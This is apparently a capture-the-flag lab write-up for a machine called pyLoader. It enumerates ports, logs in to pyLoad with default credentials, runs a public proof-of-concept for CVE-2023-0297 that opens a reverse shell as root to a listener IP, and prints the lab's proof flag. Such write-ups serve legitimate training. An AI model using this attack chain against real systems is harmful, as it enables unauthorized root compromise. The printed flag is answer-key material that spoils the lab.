# pyLoader

## Initial access

Ran `autorecon` to enumerate the target:

```
sudo autorecon 192.168.139.26
```

Open ports discovered:

- **22** — SSH (OpenSSH 8.9p1 Ubuntu 3ubuntu0.1 (Ubuntu Linux; protocol 2.0))
- **9666** — HTTP

Browsed to `http://192.168.139.26:9666` — identified as a **pyLoad** login page. Successfully logged in using the default credentials `pyload:pyload`.

Browsed to `http://192.168.139.26:9666/info` — confirmed pyLoad version 0.5.0.

Searched online for pyLoad version 0.5.0 vulnerabilities — found that it is affected by **CVE-2023-0297**, an unauthenticated remote code execution vulnerability (CWE-94: Improper Control of Generation of Code). A proof-of-concept exploit script was located at [overgrowncarrot1/CVE-2023-0297](https://github.com/overgrowncarrot1/CVE-2023-0297).

Ran the CVE-2023-0297 exploit script and caught a reverse shell using `penelope`:

```
./CVE-2023-0297.sh -l 192.168.45.208 -p 4444 -w http://192.168.139.26:9666

# penelope
root@pyloader:~/.pyload/data# whoami
root
```

The exploit provides a shell directly as `root` since the pyLoad service runs with root privileges.

Retrieved the `proof.txt` flag:

```
root@pyloader:~/.pyload/data# cd /root
root@pyloader:~# cat proof.txt 
fabd0db21179ffe31db362b848b25eb8
```

Note: There is no `local.txt` for this box.
